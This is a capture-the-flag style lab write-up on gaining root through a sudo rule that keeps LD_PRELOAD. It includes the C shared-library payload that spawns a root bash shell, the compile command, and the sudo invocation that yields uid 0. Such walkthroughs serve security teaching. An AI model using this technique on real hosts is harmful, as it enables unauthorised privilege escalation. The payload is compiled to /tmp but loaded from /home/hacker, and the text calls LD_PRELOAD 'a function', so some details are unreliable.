* **Difficulty**: Medium
* **Categories**: SUDO
* **Description**: The user can exploit a vulnerable SUDO configuration with LD_PRELOAD.
* **Author**: malwaredetective

After logging into the target, you enumerate your SUDO privileges:

```bash
hacker@root-crawler-level-13:~$ sudo -l
Matching Defaults entries for hacker on root-crawler-level-13:
    env_reset, mail_badpass,
    secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin, use_pty,
    env_keep+=LD_PRELOAD

User hacker may run the following commands on root-crawler-level-13:
    (root) NOPASSWD: /usr/local/bin/hacker-motd
```

You can run the binary `/usr/local/bin/hacker-motd` with SUDO rights, however the most notable discovery is the presence of `LD_PRELOAD`. LD_PRELOAD is a function that allows any program to use shared libraries. When checking sudo permissions, keep an out for `env_keep+=LD_PRELOAD`, which lets you load a shared library before executing a program. This can be exploited when in used in combination with a program executing as root to escalate your privileges.

First, we need to craft our payload that we will compile into a shared library. The code below will launch a bash shell as the root user.

```c
#include <stdio.h>
#include <sys/types.h>
#include <stdlib.h>

void _init() {
    unsetenv("LD_PRELOAD");
    setgid(0);
    setuid(0);
    system("/bin/bash");
}
```

Then we compile our payload into a shared library:

```bash
hacker@root-crawler-level-13:~$ gcc -fPIC -shared -nostartfiles /tmp/payload.c -o /tmp/payload.so
/tmp/payload.c: In function ‘_init’:
/tmp/payload.c:7:9: warning: implicit declaration of function ‘setgid’ [-Wimplicit-function-declaration]
    7 |         setgid(0);
      |         ^~~~~~
/tmp/payload.c:8:9: warning: implicit declaration of function ‘setuid’ [-Wimplicit-function-declaration]
    8 |         setuid(0);
      |         ^~~~~~
```

Finally, we execute a program with SUDO rights and set the `LD_PRELOAD` option pointing to our shared object file: 

```bash
hacker@root-crawler-level-13:~$ sudo LD_PRELOAD=/home/hacker/payload.so /usr/local/bin/hacker-motd
root@root-crawler-level-13:/home/hacker# id
uid=0(root) gid=0(root) groups=0(root)
```
